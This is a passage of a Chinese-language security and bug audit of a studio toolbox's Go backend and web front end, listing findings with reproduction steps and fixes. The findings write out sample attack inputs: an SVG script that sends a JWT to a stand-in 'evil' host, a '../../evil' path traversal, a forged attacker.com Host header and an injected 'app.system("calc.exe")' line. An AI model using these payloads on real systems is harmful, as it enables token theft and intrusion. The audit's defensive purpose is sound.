#### [P0-08] `/api/v1/yingce/media/` 无鉴权跨租户暴露且允许同源渲染 `.svg` 造成存储型 XSS 窃取 JWT
- **精确路径与行号**：
  - `services/core-engine/cmd/core-engine/main.go:1167-1176,1897-1899`（将 `/api/v1/yingce/media/` 列入公开免鉴权白名单）
  - `services/core-engine/internal/yingce/tasks.go:714-740,809-811`（直接以原扩展名落盘并通过 `http.ServeFile` 输出，未设 `Content-Security-Policy`、`X-Content-Type-Options: nosniff` 或禁止 `.svg` 内联渲染）
- **问题根因**：攻击者配置恶意 BYOK 上游返回包含 `<script>fetch('https://evil/?t='+localStorage.getItem('huahua_v6_conn_state'))</script>` 的 `.svg` 资源，任务引擎将其保存至 `/api/v1/yingce/media/<file>.svg`；管理员或团队成员访问该同源链接时，浏览器以 `image/svg+xml` 执行内嵌脚本，直接盗取云端管理员 JWT！同时该目录无租户鉴权，任意未登录外网访客可枚举/读取全工作室生成的私密分镜图与视频。
- **复现路径**：配置自定义上游返回 `data:image/svg+xml` 或 `.svg` 链接含 `<script>alert(document.domain)</script>` -> 触发画布生成 -> 浏览器打开返回的 `/api/v1/yingce/media/xxx.svg`，脚本在同源下立即执行。
- **可落地修复方案**：
  1. 强制将 `/api/v1/yingce/media/` 纳入鉴权与房间/租户访问控制（改为短效签名票据 URL，而非公开路径）。
  2. 对所有产出媒体强制设置 `X-Content-Type-Options: nosniff`、`Content-Security-Policy: default-src 'none'; sandbox`；对 `.svg` / `.html` 等可执行脚本格式强制 `Content-Disposition: attachment` 或拒绝落地仅保留安全位图（PNG/JPEG/WebP）及音视频格式。

#### [P0-09] 多人协作画布存在 `viewer` 越权提权为 `editor` 与 WS `roomId` 路径穿越写文件漏洞
- **精确路径与行号**：
  - `services/core-engine/internal/collab/hub.go:1320-1324`（`ServeWSWithRole` 下发 `room_init` 时未清空 `stateView.InviteCode`）
  - `services/core-engine/internal/collab/hub.go:2082-2118,2227`（WS 入口接受未消毒的 `roomId` 并直接拼入 `filepath.Join(h.storageDir, snap.ID+".json")`）
- **问题根因**：
  1. REST 接口查看画布详情时对非编辑角色脱敏了邀请码，但 WebSocket `ServeWSWithRole` 构造 `stateView` 时遗漏了 `stateView.InviteCode = ""`，把该房间的编辑邀请码（`HH-ED-...`）明文推送给了只读观众 `viewer` / 评论者 `commenter`。
  2. `GetOrCreateRoom(roomID)` 未过滤 `..`、`/`、`\`，传入 `?roomId=../../evil` 会导致 `saveRoomSnapshot` 在沙箱存储目录之外创建/覆盖 `.json` 文件。
- **复现路径**：以 `viewer` 权限连接 `/ws/collab?roomId=room-main-studio` -> 在浏览器 DevTools 查看 `room_init` 帧里的 `state.inviteCode` -> 调用 `POST /api/v1/collab/rooms/join` 即可秒升 `editor` 篡改删除全画布。
- **可落地修复方案**：
  1. 在 `ServeWSWithRole` 中当 `role != RoleOwner && role != RoleEditor` 时强制置空 `stateView.InviteCode = ""` 与 `stateView.Invites = nil`。
  2. 在 `collab.Hub` 所有房间入口对 `roomID` 强制执行白名单正则 `^[a-zA-Z0-9_-]{3,64}$` 校验，不合法直接返回 `400 Bad Request`。

#### [P0-10] 认证系统存在首注册管理员接管漏洞与锁内 PBKDF2 致全局 DoS
- **精确路径与行号**：
  - `services/core-engine/internal/auth/auth.go:241-244`（当系统无活跃管理员时，公开注册接口直接授予下一个注册者 `RoleAdmin`）
  - `services/core-engine/internal/auth/auth.go:281-301,566-576`（`Login` 持有排他写锁 `s.mu.Lock()` 执行 100,000 轮 PBKDF2，且无登录失败速率限制）
- **问题根因**：
  1. 生产云端刚部署启动尚未初始化管理员、或原管理员被误禁用/删库瞬间，外部匿名攻击者只需抢先调用公开 `/api/v1/auth/register` 即可直接夺取系统最高管理员权限。
  2. `Login` 长时间持有 `s.mu.Lock()` 做 CPU 密集的 10 万轮哈希验密，导致所有并发的 `VerifyToken`（需要 `s.mu.RLock()`）全部卡死，10 个并发错误登录请求即可瘫痪整台服务器。
- **复现路径**：向云端 `/api/v1/auth/login` 并发发送 20 个随机密码 POST 请求，全站所有在线已登录用户的 API 请求同步卡顿数秒乃至超时。
- **可落地修复方案**：
  1. 禁止公开 `/api/v1/auth/register` 自动授予 `RoleAdmin`；首个管理员账号必须通过启动引导环境变量（`HUAHUA_BOOTSTRAP_ADMIN_USER/PASS`）或 CLI 命令初始化。
  2. `Login` 先加 `RLock` 拷贝用户盐值与哈希后立即释放锁，在**无锁状态**下计算 PBKDF2，校验通过后再短时间加写锁签发/记录会话；同时对同一 IP/用户名增加令牌桶限流与失败退避锁定（如 5 次失败锁定 15 分钟）。

#### [P0-11] Host Header 注入污染支付异步回调地址、离线租约签发者及微信回调链接
- **精确路径与行号**：
  - `services/core-engine/cmd/core-engine/main.go:1972-1988,906,787`（`requestBaseURL` 无条件信任 `X-Forwarded-Proto`、`X-Forwarded-Host` 与 `r.Host`）
  - `services/core-engine/internal/usportal/http_handler.go:1328-1347`（微信扫码回调地址同样盲信外部 Host 头）
- **问题根因**：反向代理配置不严或直连公网时，攻击者伪造请求头 `X-Forwarded-Host: attacker.com`，导致服务端向支付宝/微信/易支付下单时把 `notify_url` 填成 `https://attacker.com/api/v1/payment/notify/...`，支付平台会把包含商户签名/交易详情的回调发给攻击者，或诱骗用户跳转到钓鱼域名。
- **复现路径**：下单请求附带 `X-Forwarded-Host: evil.example.com` 调用 `POST /api/v1/membership/order/create`，观察发往支付渠道的 `notify_url` 已被污染。
- **可落地修复方案**：
  1. 引入显式配置项 `HUAHUA_PUBLIC_BASE_URL`（如 `https://studio.example.com`），支付回调 `notify_url`、微信 OAuth `redirect_uri` 与租约 `issuer` 必须严格使用该固定配置值。
  2. 仅当设置了可信反代白名单（`HUAHUA_TRUSTED_PROXIES`）且对端 IP 命中时才读取 `X-Forwarded-*`，否则忽略。

#### [P0-12] 充值中心收款二维码为 FNV-1a 伪造哈希矩阵 SVG，微信/支付宝 100% 无法扫码支付（商业支付阻断）
- **精确路径与行号**：
  - `apps/workspace-web/app.js:1670-1700,1760`（`renderDeterministicMatrixSvg` 用 FNV-1a 伪随机位填充 21×21 网格，外观像二维码但完全不满足 ISO/IEC 18004 标准）
- **问题根因**：后端 `wechat_native` / `alipay` / `epay` / `xunhupay` / `zhifufm` 已真实获取了 `payCodeUrl`（如 `weixin://wxpay/bizpayurl?pr=...`），但前端在支付弹窗中调用了占位函数 `renderDeterministicMatrixSvg(order.payCodeUrl)` 绘制伪造点阵，既无版本/格式信息也无 Reed-Solomon 纠错码，微信/支付宝扫一扫完全无法识别！
- **复现路径**：在「充值与卡密兑换」选择微信扫码或支付宝下单 -> 弹出收银台二维码弹窗 -> 用手机微信/支付宝扫描弹窗二维码 -> 无法识别任何内容。
- **可落地修复方案**：
  1. 在前端引入经过验证的纯本地轻量 ISO/IEC 18004 QR Code 编码器（如内置精简 `qrcodegen.js`）或由 Go 后端直接提供真实标准 QR SVG/PNG 生成端点 `/api/v1/payment/orders/{id}/qr.svg`（仅限订单本人访问），彻底删除 `renderDeterministicMatrixSvg`。
  2. 对 `weixin://`、`alipays://` 等原生扫码协议展示真实可扫 QR，同时保留“打开收银台页面”链接按钮应对易支付等跳转收银台模式。

#### [P0-13] 六大高频收费功能实为纯模板/伪造 URL/电子蜂鸣器输出，却照常扣除真实付费积分（商业信任红线）
- **精确路径与行号**：
  - `services/core-engine/internal/assistant831/service.go:813-871`（`executeBatchCopyWithBilling` **未发起任何真实 HTTP 请求**，直接拼接虚假 `videoUrl` 却按每镜 **25 积分**真实扣费结算）
  - `services/core-engine/internal/creation/service.go:347-495`（`GenerateCombatPrompts` 零 LLM 调用，固定规则字符串模板却扣 `llm_prompt` 积分）
  - `services/core-engine/internal/creation/service.go:719-762`（`RecommendBGM` 仅 3 组硬编码关键词判断却扣 `llm_prompt` 积分）
  - `services/core-engine/internal/creation/service.go:873-917`（`GenerateMangaPrompts` 仅把角色外貌字符串拼接到镜头前却扣 `manga_gen` 积分）
  - `services/core-engine/internal/creation/service.go:964-991`（`GenerateCovers` 仅绘制纯色线性渐变 PNG 却扣 `image_gen` 积分）
  - `services/core-engine/internal/creation/audio_video_docx.go:177,190-265,343-475` + `apps/workspace-web/app.js:11008,11034`（云端模式禁用自定义 VoxCPM 后 100% 回退到 `SynthesizeHarmonicSpeechWAV` 合成正弦波音调蜂鸣器而非人声，却仍扣除 `tts_synth` 真实积分，且前端宣传为“内置高保真合成”）
- **问题根因**：MVP 阶段为打通计费流水而把“规则模板/占位合成器”接在了真实预冻结+实扣账本引擎上，上线后用户花真钱充值积分却买到不可用的假视频链接、模板拼接文或电子滴答声，极易引发严重客诉与退款纠纷。
- **复现路径**：在充值后分别执行 831 剧集生视频、云端 TTS 配音、打戏提示词、剧集封面生成，账户积分实时减少，但产出分别是伪造 URL、蜂鸣音 WAV、固定模板文案与纯色渐变图。
- **可落地修复方案**：
  1. **硬性商业规则**：任何未真正调用外部商业 AI 模型（LLM/文生图/图生视频/真实语音合成）或 831 真实算力接口的“本地规则工具/离线模板引擎/占位波形”，**一律不得扣除付费积分**（`cost = 0`），并在 UI 明确标注「本地规则模式（免费）」或「需绑定真实 AI/VoxCPM/831 通道后开启 AI 增强」。
  2. 将 `combat-prompt`、`bgm-recommender`、`ai-manga-assistant`、`cover-generator` 接入 `internal/yingce` 统一真实模型通道调度器，仅在真实上游模型返回成功产出时结算积分，失败 100% 退分；`tts-studio` 在云端配置真实商业/自建 VoxCPM/CosyVoice/Edge-TTS 服务端点，彻底禁止对蜂鸣器波形收钱。

#### [P0-14] 游戏大厅并发 Map 读写竞态导致 Go 进程 `fatal error` 整机崩溃
- **精确路径与行号**：
  - `services/core-engine/internal/ecosystem/games_m8.go:765,794-797,805,837,845,955,1273,1297,1344,1479`（在 `ddzMu` / `monopolyMu` 锁下直接修改 `s.data.DdzRooms` 和 `s.data.MonopolyRooms` 两个 map，之后才加 `s.mu` 保存）
  - `services/core-engine/internal/ecosystem/service.go:778-788`（`saveLocked()` 仅持有 `s.mu` 就对整个 `s.data` 执行 `json.MarshalIndent`，并发读取 `DdzRooms`/`MonopolyRooms`）
- **问题根因**：`ecosystem.Service` 拆出了三把互不协调的锁（`s.mu`、`ddzMu`、`monopolyMu`），但三者共同操作同一个持久化根结构体 `s.data`。只要有任意成员在玩桌宠/影视/排行榜触发 `saveLocked()`（持 `s.mu` 遍历全部 map 序列化），同时另一人创建/操作斗地主或大富翁房间（仅持 `ddzMu`/`monopolyMu` 写入 map），Go 运行时会直接触发不可恢复的 `fatal error: concurrent map iteration and map write`，**整台云端服务器或本机微内核瞬间宕机**！
- **复现路径**：并发向 `/api/v1/ecosystem/doudizhu/rooms` 与 `/api/v1/ecosystem/games/score` 发起压测（10 并发持续 2 秒），`go test -race` 或运行期即稳定触发崩溃。
- **可落地修复方案**：
  1. 统一锁层级：废除独立 `ddzMu`/`monopolyMu`，全部统一由 `s.mu` 保护 `s.data`；或将 `DdzRooms`、`MonopolyRooms` 拆出独立快照文件与独立结构体，避免 `saveLocked()` 跨锁序列化它们。
  2. 在 CI 中强制开启 `go test -race ./internal/ecosystem/...` 回归护栏。

#### [P0-15] 跨模块高危越权、隐私窥屏与认证会话泄露集群
- **精确路径与行号**：
  1. **授权握手 IDOR**：`services/core-engine/cmd/core-engine/m7_routes.go:213-215` —— `/api/v1/license/handshake` 仅当 `uid == ""` 才取 JWT 用户，未检查 `mode == "server" && !isS2SVerified(r)`，任意登录用户可在请求中传他人 `userId` 探测/操作他人设备授权绑定。
  2. **海外榜单普通用户清空全库**：`services/core-engine/internal/overseasrank/http_handler.go:262-278` —— `POST /api/v1/overseas-ranking/reset-demo` 缺少 `requireAdmin` 校验，云端任意普通成员可一键清空工作室积累的全部海外剧调研数据。
  3. **Piik 屏幕共享无房间 ACL 任意窥屏与广播劫持**：`services/core-engine/internal/ecosystem/service.go:527-664` —— `ListPiikRooms` 返回全部房间，`/ws/piik` 既无成员白名单也无房间口令；云端任意登录用户可加入他人审片共享房间窃看实时桌面画面，甚至发送 `screen_frame` / `stop_share` 劫持或中断他人演示。
  4. **门户微信扫码轮询 2 小时内重复泄露明文 JWT + 改密旧哈希未失效**：`services/core-engine/internal/usportal/wechat_sms.go:462-470`（`GET /api/v1/portal/auth/wechat/poll?state=...` 扫码成功后持续 2 小时不断返回明文 `AccessToken`，任何在日志/历史/Referer 中截获 `state` 的人都能领走完整 JWT）；`services/core-engine/internal/usportal/http_handler.go:356-370`（用户在 `auth.Service` 改密后，门户登录失败竟回退比对未更新的 `portalUser.PasswordHash`，旧密码依然能登录！）。
- **复现路径**：云端普通用户分别调用 `POST /api/v1/overseas-ranking/reset-demo`、连接他人 `/ws/piik?roomId=...`、或重放已完成的 `/api/v1/portal/auth/wechat/poll?state=xxx` 均可直接成功。
- **可落地修复方案**：
  1. `m7_routes.go:213` 强制在 `mode == "server" && !isS2SVerified(r)` 时锁定 `uid = jwtUser.ID`，忽略请求体 `userId`。
  2. `overseas-ranking/reset-demo` 强制增加 `requireAdmin`（生产模式默认禁用或需二次确认 token）。
  3. `Piik` 房间增加 `OwnerID`、随机 6 位入房口令/邀请码及“仅主持人或被授权者可推流 `screen_frame`”鉴权校验。
  4. 微信扫码轮询改为**一次性原子消费**（返回 JWT 后立即擦除 session 中的 `AccessToken` 并标记 `consumed=true`）；统一以 `auth.Service` 为唯一密码源，删除 `usportal` 过期 `PasswordHash` 回退逻辑。

#### [P0-16] 剧集封面 Photoshop `.jsx` 脚本注释换行符逃逸导致代码注入
- **精确路径与行号**：
  - `services/core-engine/internal/creation/service.go:1110-1120`（`buildPhotoshopJSXScript` 在第 1115 行 `// 剧名: %s` 直接注入未转义的 `title`，而 `escJSX(title)` 仅用在了第 1120 行引号内）
- **问题根因**：当剧名包含换行符 `\n`（例如团队共享外部导入剧名：`剧名\napp.system("calc.exe");`），第 1115 行的 `//` 单行注释会被提前截断，换行后的恶意内容成为顶层可执行 ExtendScript 代码，剪辑师在 Photoshop 运行该 `.jsx` 时即触发本机命令执行。
- **复现路径**：封面生成请求 `dramaTitle` 传入 `"测试剧\nalert('XSS_IN_PS');"` -> 导出 `huahua_batch_cover.jsx` -> 文件第 2~3 行出现独立可执行语句 `alert('XSS_IN_PS');`。
- **可落地修复方案**：在 `buildPhotoshopJSXScript` 中先对写入注释的 `title`、`ratio` 等所有字符串剔除 `\r`、`\n` 及 `*/`，严禁将原始用户输入直接拼进脚本注释行。

---

### 🟠 P1：功能逻辑缺陷、并发竞态、前后端契约失配与资源泄漏（24 项）

#### [P1-01] 顶栏快捷「♫ 洛雪音乐」弹窗播放字段契约失配，全部曲目点击无法播放
- **精确路径与行号**：
  - `apps/workspace-web/m8.js:428`（读取 `t.audioUrl || t.url`）
  - `services/core-engine/internal/creation/audio_video_docx.go:949`（`AudioLibraryItem` JSON 字段实际为 `streamUrl`）
- **问题根因**：前后端字段名不匹配，导致 `t.audioUrl || t.url` 永远为 `undefined`，顶栏快捷音乐弹窗里点击任意曲目的播放按钮都会走进降级分支直接跳转离开当前页面。
- **复现路径**：点击顶栏「♫ 洛雪音乐」-> 在弹窗曲库列表点击任意一首音乐播放 -> 弹窗关闭并强制跳往 `audio-library` 页面，而非在弹窗直接播放。
- **可落地修复方案**：将 `m8.js:428` 改为 `const playUrl = t.streamUrl || t.audioUrl || t.url || "";` 并通过 `authMediaUrl(playUrl)` 附加认证访问。

#### [P1-02] TTS 配音 2 语速选择器契约错误，语速调节完全失效
- **精确路径与行号**：
  - `apps/workspace-web/m8.js:3140-3150`（把下拉框语速值拼入了 `emotion` 文本字符串，未设置 `speed` 字段）
  - `services/core-engine/internal/creation/audio_video_docx.go:46`（`TTSLineInput` 结构体通过 `Speed float64 \`json:"speed"\`` 读取语速，缺省回退 `1.0`）
- **问题根因**：前端误把语速写进了 `emotion` 描述文本里，后端解析 `Speed == 0` 全部默认回退 `1.0x`。
- **复现路径**：打开「TTS 配音 1 & 2」切至配音 2 页签 -> 将语速调为 `1.35x` 合成 -> 检查请求体无 `speed: 1.35`，合成音频仍按 `1.0x` 处理。
- **可落地修复方案**：在 `m8.js:3140-3150` 构造请求行时显式传入 `speed: Number(speedVal || 1.0)`，保持 `emotion` 纯净。

#### [P1-03] 大富翁桌游前后端多重断链：联机不可达、租金展示公式错误、可恶意重置与重复刷榜
- **精确路径与行号**：
  - `apps/workspace-web/m8.js:3545-3558,3600`（拉取 `/ecosystem/monopoly/rooms` 后未渲染房间大厅和加入按钮，也无结算按钮；地块弹窗租金公式写为 `baseRent * Math.max(1, level)`）
  - `services/core-engine/internal/ecosystem/games_m8.go:1169,1374,1450-1476`（后端实际扣租为 `baseRent * (1 + level)`；且 `ActMonopolyRoom` 中 `action == "start"` 未校验房间状态允许败方在游戏进行中强制重开；`action == "settle"` 允许重复提交刷排行榜）
- **问题根因**：前端只实现了“创建单人开局”路径、遗漏多人加入大厅 UI 与结算触发；租金计算差 1 倍（1 级房前端显示 1x，后端扣 2x）；后端状态机缺少合法跃迁约束与已结算幂等锁。
- **复现路径**：创建大富翁房间后第二位成员打开大富翁页签无法看到并加入该房间；购买 1 级地产后实际扣租是面板显示租金的 2 倍；调用 `action: "start"` 可随时重置正在进行的牌局。
- **可落地修复方案**：
  1. `m8.js` 补全大富翁在线房间列表与「加入房间」/「结束结算」按钮，将展示租金统一为 `baseRent * (1 + Number(tile.level || 0))`。
  2. `games_m8.go` 限制 `start` 仅在 `room.Status == "waiting"` 且房主可调用，`settle` 增加 `room.Settled` 幂等标记防止重复刷榜。

#### [P1-04] 坦克大战提交伪造随机分数，FC 模拟器仅读 16 字节头即刷 500 分
- **精确路径与行号**：
  - `apps/workspace-web/m8.js:3672-3676`（`submitManualTankScore` 完全忽略 iframe 游戏真实得分，硬编码提交 `800 + Math.floor(Math.random() * 600)`）
  - `apps/workspace-web/m8.js:4002-4017`（`inspectLocalNesRom` 仅校验 `NES\x1a` 16 字节文件头就 toast 成功并上报 500 分，页面没有任何真实 NES 模拟器运行时）
- **问题根因**：游戏大厅排行榜接入流于形式，坦克大战未与 `assets/arcade/tank.html` 通过 `postMessage` 通信取分；FC 页签未嵌入真实 WASM/JS 模拟器内核（如 jsnes）。
- **复现路径**：打开坦克大战直接点“上传分数”无需游玩即得 800~1400 随机高分；FC 页签拖入任意 16 字节 `NES\x1a` 假文件直接刷榜 500 分。
- **可落地修复方案**：
  1. `tank.html` 在每局结束时向父窗口 `postMessage({ type: "tank_game_over", score, wave })`，父页面验证消息来源并只允许上报真实局内得分。
  2. FC 模块要么集成纯本地开源 `jsnes` 真机渲染与手柄映射，要么诚实标注为“本地 ROM 校验与外置模拟器启动器”并禁止刷排行榜分。

#### [P1-05] 多工具全页重绘清空用户未保存表单内容（含 831 导入剧本被覆盖为示例文本！）
- **精确路径与行号**：
  - `apps/workspace-web/app.js:10379,10385,10392,10434`（`831-add-script` 点“结构化拆章预览”后重调 `render831AddScript`，将标题和正文覆盖回硬编码的 2 章示例文本）
  - `apps/workspace-web/m8.js:2602,2610`（`bug-feedback` 上传截图后重绘整页，清空已填写的标题/复现步骤）
  - `apps/workspace-web/app.js:10616-10646,10713`（`combat-prompt`）、`10741-10743,10788`（`bgm-recommender`）、`10835-10837,10893`（`ai-manga-assistant`）、`10909-10930,10989`（`cover-generator`）、`11183-11197,11228`（`copywriting`）
- **问题根因**：渲染函数直接将硬编码默认字符串（`sampleText` / `defaultStory` / `"风雪断魂刀"`）写进 `vp.innerHTML`，而未把用户输入双向保存在 `m5State` / `m8State` 中，导致任何局部操作触发重绘即彻底丢失用户输入。
- **复现路径**：在「添加剧本」导入本地 60 集 `.txt` 剧本 -> 点击「🔍 结构化拆章预览」-> 上方编辑框瞬间变回 `《断魂刀外传·新上传剧本》` 2 章示例 -> 用户点击「💾 正式保存」实际保存了假示例剧本！
- **可落地修复方案**：将表单输入值统一托管在模块状态对象中，且预览/上传/生成动作只局部更新结果容器（如 `#resultContainer.innerHTML = ...`），严禁整页重建表单 DOM。

#### [P1-06] 三大搜索框无防抖 `oninput` 重建 DOM 破坏中文输入法，斗地主每次选牌重拉全量 HTTP
- **精确路径与行号**：
  - `apps/workspace-web/app.js:11381,11429-11432`（`audio-library` 搜索框 `oninput="searchAudioLibInput(this.value)"` 直接整页重绘）
  - `apps/workspace-web/app.js:9262,9377-9380`（`personal-memo` 搜索框 `oninput` 直接整页重绘）
  - `apps/workspace-web/app.js:9701,9769-9773`（`daily-work` 按人员筛选 `oninput` 直接整页重绘）
  - `apps/workspace-web/m8.js:3487-3491`（斗地主点击选牌 `toggleDdzCardSelect` 调用 `paintDoudizhuStage`，触发重新拉取 `/api/v1/ecosystem/doudizhu/rooms`）
- **问题根因**：把高频交互事件直接绑定到重型全量渲染/请求函数上，缺少 `debounce` 与局部列表刷新。
- **复现路径**：在音效库搜索框切换中文输入法键入“风雪”，每按一个字母光标立刻失焦且触发一次后端 API 请求，无法正常打字；斗地主选 5 张连对发 5 次 HTTP GET 房间列表。
- **可落地修复方案**：为搜索框增加 300ms 防抖并监听 `compositionstart`/`compositionend`，仅重绘表格/列表区域而非整页；斗地主选牌仅切换对应牌面 DOM 的 `.selected` 样式类，零 HTTP 请求。

#### [P1-07] 定时器泄漏、Piik 无停止共享按钮且创建房间覆盖 M8 娱乐中心页签
- **精确路径与行号**：
  - `apps/workspace-web/m8.js:3246,3855` 与 `apps/workspace-web/app.js:8917-8930`（离开 `entertainment-suite` 或切换页签时从未清除 `m8State.arcade.tetris.timer`，且在娱乐页签间切换未停止 Piik 广播与 WS）
  - `apps/workspace-web/app.js:1721`（`state.payPollTimer` 未在 `navigateTo` 或登出切模式时清理）
  - `apps/workspace-web/app.js:12102-12203`（Piik 共享界面缺少「停止共享」按钮，只能切走页面终止；`createPiikRoomAction` 第 12140 行直接调用旧版 `renderEntertainmentSuite` 导致 M8 新增的斗地主/大富翁/坦克/俄罗斯方块/FC/民国页签全部消失！）
- **问题根因**：M5 与 M8 两套代码分文件叠加，生命周期清理钩子未统一注册。
- **复现路径**：开始俄罗斯方块后直接点左侧导航切去“工具首页”，控制台后台每 420ms 仍在持续触发 `stepTetrisMove`；在 Piik 页签新建一个共享房间，整个娱乐中心瞬间退化回 3 页签旧版 UI。
- **可落地修复方案**：建立全局统一的 `registerActiveDisposer(fn)` 机制，在 `navigateTo()` 与子页签切换时统一执行全部清理器（含 `tetris.timer`、`snake.timer`、`piikBroadcastTimer`、`piikWs`、`payPollTimer`）；Piik 界面补充「⏹ 停止共享」按钮，并将 `app.js:12140` 改为调用 `window.renderM8EntertainmentSuite`。

#### [P1-08] `.NET 10` 桌面外壳未持续消费子进程 `StandardOutput` 管道，日志超 ~4KB 即引发微内核写死锁
- **精确路径与行号**：
  - `apps/desktop-shell/Program.cs:287-293`（重定向了 `RedirectStandardOutput = true` 后，仅执行一次 `ReadLine()` 读取启动握手 JSON，之后再无后台线程排空 `stdout`）
- **问题根因**：Windows 匿名管道缓冲区默认仅 4KB。当 Go `core-engine.exe` 在运行期间因调试输出、panic 或库日志向 `stdout` 写入超过 4KB 字节时，Go 进程的 `os.Stdout.Write` 会永久阻塞，导致整个微内核假死、前端所有接口超时！
- **复现路径**：由 `HuahuaToolbox.exe` 启动后，触发微内核向 stdout 累计输出 >4KB 内容，桌面端立即卡死无响应。
- **可落地修复方案**：在 `Program.cs:293` 读完首行握手后，立即挂接 `coreProcess.OutputDataReceived += (_, e) => { ... }; coreProcess.BeginOutputReadLine();`（同步处理 `ErrorDataReceived` 写入滚动日志文件），确保管道永不阻塞。

#### [P1-09] Go 后端四处并发数据竞态（解锁后序列化指针 / 并发写共享 `.tmp` / TOCTOU 覆盖成功状态）
- **精确路径与行号**：
  1. `services/core-engine/cmd/core-engine/main.go:1785-1802`：`demoTimeline` 在解锁 `demoTimelineMu` 后直接把共享可变指针传入 `writeJSON` 序列化，与并发写操作竞态（且全局不持久化重启丢失）。
  2. `services/core-engine/internal/membership/engine.go:369-378,952-1032`：`GetOrCreateUser` / `GetState` 等接口直接返回内部 map 中的可变结构体指针，调用方读字段与并发扣费写字段形成数据竞争。
  3. `services/core-engine/internal/collab/hub.go:1564,2222-2233`：多协程在 `room.mu` 锁外并发执行 `saveRoomSnapshot`，同时读写同一个固定临时文件 `<roomID>.json.tmp` 再 `os.Rename`，高并发编辑下会报 `ENOENT` 或损坏房间快照。
  4. `services/core-engine/internal/yingce/tasks.go:327-335,417-449`：`failAndRefund` 与异步轮询成功提交存在 TOCTOU 窗口，任务取消/超时路径可能覆写已 `succeeded` 的结果并错误触发双退分。
- **复现路径**：启用 `go test -race ./...` 对上述接口执行 5 并发混合读写，竞态检测器可直接捕获 Data Race。
- **可落地修复方案**：所有读接口在持锁状态下深拷贝（`clone`）再返回；`saveRoomSnapshot` 改为单房间串行保存锁 + 随机后缀 `.tmp.<rand>` 原子重命名；`yingce` 任务状态变更用单一 CAS（`if task.Status != StatusRunning && task.Status != StatusQueued { return }`）加互斥锁保证终态不可逆。

#### [P1-10] 自研 WebSocket 层缺失分片帧支持、读写超时与心跳保活，慢客户端阻塞全房间广播
- **精确路径与行号**：
  - `services/core-engine/internal/ws/ws.go:62-154`（`ReadMessage` 忽略 `FIN=0` 与 `opcode=0x0` 续传帧；未设 `SetReadDeadline`/`SetWriteDeadline`；`Broadcast` 在循环中同步直写网络套接字）
- **问题根因**：
  1. 浏览器发送大图/长 JSON（如 Piik 画面帧或大型画布节点）超过单帧分片阈值时会被拆成多帧，后端未拼装导致 JSON 解析失败断连。
  2. 移动网络掉线未发 TCP FIN 时，服务端读协程永不退出造成 goroutine 与连接句柄泄漏；某一个慢网速成员的 TCP 写缓冲满时会把整个聊天群/协作画布的广播循环一起拖死。
- **复现路径**：向 `/ws/collab` 发送一个分片文本帧即解析报错；模拟一个丢包挂起客户端后，同房间其他正常用户的实时光标同步全部卡顿。
- **可落地修复方案**：支持 `FIN=0` + continuation 帧重组并限制单消息最大字节数；每个连接引入有界发送队列（如缓冲 64 条的 `chan []byte`）+ 独立写协程 + `SetWriteDeadline(10s)` + 每 30 秒 Ping/Pong 心跳探测，超时或队列满自动踢除僵尸连接。

#### [P1-11] 影策异步生视频轮询写死 10 秒必超时且 4 QPS 轰炸上游，`volcengine-v4` 鉴权错误
- **精确路径与行号**：
  - `services/core-engine/internal/yingce/tasks.go:125,522`（异步轮询写死 40 次 × 250ms = **10 秒总超时**；且所有任务仅存内存不落盘，重启丢失并使预冻积分卡死；`MaxConcurrentTasks` 配置未实际限流；无已完成任务淘汰机制持续涨内存）
  - `services/core-engine/internal/yingce/expression.go:301-303`（`authType == "volcengine-v4"` 实际发送的是 `Authorization: Bearer <key>` 而非火山引擎标准 HMAC-SHA256 SigV4 签名）
  - `services/core-engine/internal/yingce/manifest.go:583`（向前端接口泄露服务器本地绝对路径 `SourcePath`）
- **问题根因**：真实 Seedance / Kling / Wanx / Veo 视频生成普遍耗时 60~300 秒，10 秒超时意味着接入真实上游 100% 失败退款且以每秒 4 次高频轮询触发上游 429 封禁；火山引擎方舟/视觉 SigV4 通道无法认证通过。
- **复现路径**：配置任一真实异步视频生成渠道发起画布生成 -> 10 秒后必然报超时失败；配置 `volcengine-v4` 通道收到上游 `401 InvalidSignature`。
- **可落地修复方案**：
  1. 将视频轮询改为指数退避（初始 2s，上限 10s，总超时可配置默认 10 分钟），并发池用带容量信号量 `chan struct{}` 真实执行 `MaxConcurrentTasks`。
  2. 任务元数据持久化落盘，启动恢复时对未终结任务自动对账或安全退回预冻积分，定期清理超过 7 天的终态任务记录。
  3. 完整实现火山引擎 HMAC-SHA256 SigV4 规范签名；删除对外返回的 `SourcePath` 字段。

#### [P1-12] 会员套餐兑换降级覆盖高阶年卡、过期积分未剔除、非法支付回调刷盘挤掉正常幂等记录
- **精确路径与行号**：
  - `services/core-engine/internal/membership/engine.go:644-654`（兑换附带会员等级的卡密时直接覆写 `u.PlanID`，高阶年卡/旗舰版兑换一张月卡反而被降级！）
  - `services/core-engine/internal/membership/engine.go:1035`（`returnToLotsLocked` 退回积分时未跳过已过期或已撤销批次）
  - `services/core-engine/internal/membership/engine.go:990-1010`（`recomputeBalancesLocked` 统计余额未剔除已过期 `ExpiresAt` 批次）
  - `services/core-engine/internal/payment/gateway.go:571-607`（验签失败的恶意支付回调也会写入审计并刷盘，达到上限后按 FIFO 驱逐早期合法的已入账 `EventID` 幂等记录！）
- **问题根因**：等级权重未做升阶比较；账本批次生命周期校验不闭环；回调审计日志与防重放幂等表共用容量上限。
- **复现路径**：年卡用户兑换一张体验月卡立即掉回月卡；向 `/api/v1/payment/notify/alipay` 连续发送 5000 次无效伪造回调，将触发 5000 次磁盘 I/O 并冲掉历史订单幂等键。
- **可落地修复方案**：
  1. 定义套餐权重等级（`free < pro_monthly < pro_yearly < studio_flagship`），仅在目标等级 `>=` 当前有效等级时切换，否则顺延有效期或仅加积分。
  2. `recomputeBalancesLocked` 与 `returnToLotsLocked` 严格校验 `!lot.Revoked && (lot.ExpiresAt.IsZero() || lot.ExpiresAt.After(now))`。
  3. 将“已入账幂等索引表（按订单号/上游流水号持久保存）”与“失败回调告警日志（内存环形缓冲 + 限流）”彻底分离，验签失败直接返回 400 不刷盘。

#### [P1-13] 剧集制作/分集工作流忽略真实输入视频与封面输出空壳占位草稿，粗剪转时间线丢失视频探测信息
- **精确路径与行号**：
  - `services/core-engine/internal/editing/roughcut_workflow_mix.go:743,864-899`（`RunProductionWorkflow` 同时服务 `production-workflow` 和 `series-workflow`：未读取 `req.InputDir` 中的真实视频，未调用 FFmpeg 裁剪/压制，已解析的 `absExistingCovers` 变量根本未使用；仅生成纯色半分辨率 PNG 和 `assets=nil` 的空剪映占位草稿）
